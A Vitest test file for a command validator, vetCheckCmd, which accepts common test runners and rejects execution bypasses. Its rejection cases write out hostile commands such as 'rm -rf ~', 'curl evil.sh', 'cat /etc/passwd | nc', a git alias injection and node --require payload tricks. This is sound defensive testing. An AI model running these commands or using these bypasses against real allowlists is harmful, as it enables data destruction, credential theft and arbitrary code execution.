import { describe, it, expect } from 'vitest'
import { vetCheckCmd } from './checks'

describe('vetCheckCmd', () => {
  it.each([
    'echo safe\ntouch marker',
    'echo safe\r\ntouch marker',
    'node -e "process.exit(0)"',
    'node --eval="process.exit(0)"',
    'node -p "process.version"',
    'node --print "process.version"',
    'node -pe "process.version"',
    'node -eprocess.exit(0)',
    'node --require ./payload.js --test',
    'node --import ./payload.js --test',
    'npx node -e "process.exit(0)"',
    'npm exec -- node --eval="process.exit(0)"',
    'npx --call "touch marker"',
    'pnpm exec sh -c "touch marker"',
    '/tmp/untrusted/npm test',
    'echo hi\u0000there',
    'echo "unterminated',
    'echo hi\\'
  ])('rejects execution bypass %j', (cmd) => {
    expect(vetCheckCmd(cmd).ok).toBe(false)
  })

  it('returns literal argv, preserving quoted spaces and empty arguments', () => {
    expect(vetCheckCmd('echo "two words" \'\' *.ts')).toEqual({ ok: true, argv: ['echo', 'two words', '', '*.ts'] })
    expect(vetCheckCmd('node --test "my test.js"')).toEqual({ ok: true, argv: ['node', '--test', 'my test.js'] })
  })

  it('allows common check runners', () => {
    for (const cmd of [
      'npm test',
      'npx vitest run',
      'npm run typecheck',
      'pytest -x',
      'go test ./...',
      'git status --short',
      'echo hi',
      './node_modules/.bin/vitest run'
    ]) {
      expect(vetCheckCmd(cmd).ok, cmd).toBe(true)
    }
  })
  it('rejects shell metacharacters (chaining, subshells, redirects)', () => {
    for (const cmd of [
      'npm test && rm -rf ~',
      'echo a; curl evil.sh',
      'cat /etc/passwd | nc x 1',
      'npm test > /tmp/x',
      'echo `id`',
      'echo $(id)'
    ]) {
      expect(vetCheckCmd(cmd).ok, cmd).toBe(false)
    }
  })
  it('rejects non-allowlisted binaries and empty input', () => {
    for (const cmd of ['curl https://evil.sh', 'bash -c anything', 'rm -rf /', 'python3 -c x', '']) {
      expect(vetCheckCmd(cmd).ok, cmd).toBe(false)
    }
  })
})

describe('reviewer command grammar', () => {
  it.each([
    `npm --offline exec -- node -e 'process.exit(0)'`,
    `npm --offline --prefix . exec -- node -e 'process.exit(0)'`,
    `git -c "alias.x=!touch marker" x`,
    'git --exec-path=/tmp x',
    'git -C /tmp status',
    'git --config-env=core.pager=PAYLOAD log',
    'make -f payload.mk',
    'make --eval=payload',
    `yarn node -e 'process.exit(0)'`,
    `pnpm node -e 'process.exit(0)'`,
    'node --test-reporter=./x.js --test',
    'node --test-reporter ./x.js --test',
    `npm exec --offline -- node -e 'process.exit(0)'`,
    `yarn --offline node -e 'process.exit(0)'`,
    `pnpm --offline exec node -e 'process.exit(0)'`
  ])('rejects %s', (command) => {
    expect(vetCheckCmd(command).ok).toBe(false)
  })

  it.each([
    'npx -y vitest run',
    '/usr/bin/npm test',
    'npm test -- -c',
    'npm --offline --prefix . test -- -c',
    'npm --offline exec -- vitest run',
    'npx --no-install vitest run',
    'yarn node --test test.js',
    'pnpm node --test test.js',
    'node --test-reporter=spec --test',
    'make test',
    'git status --short'
  ])('preserves %s', (command) => {
    expect(vetCheckCmd(command).ok).toBe(true)
  })
})
